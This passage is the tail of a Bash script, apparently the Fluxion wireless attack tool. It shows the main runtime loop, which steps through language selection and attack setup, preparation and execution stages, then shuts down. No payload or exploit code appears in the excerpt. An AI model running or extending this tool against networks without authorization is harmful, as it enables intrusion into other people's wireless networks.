  # I've reported the bug, we can add it when fixed.
  local sequence=(
    "set_language"
    "set_attack"
    "prep_attack"
    "run_attack"
  )

  while true; do # Fluxion's runtime-loop.
    if ! fluxion_do_sequence fluxion sequence[@] && [ "$FLUXIONAuto" ]; then
      fluxion_status "RESULT none"
      exit 1
    fi
  done

  fluxion_shutdown
}

fluxion_main # Start Fluxion

# FLUXSCRIPT END
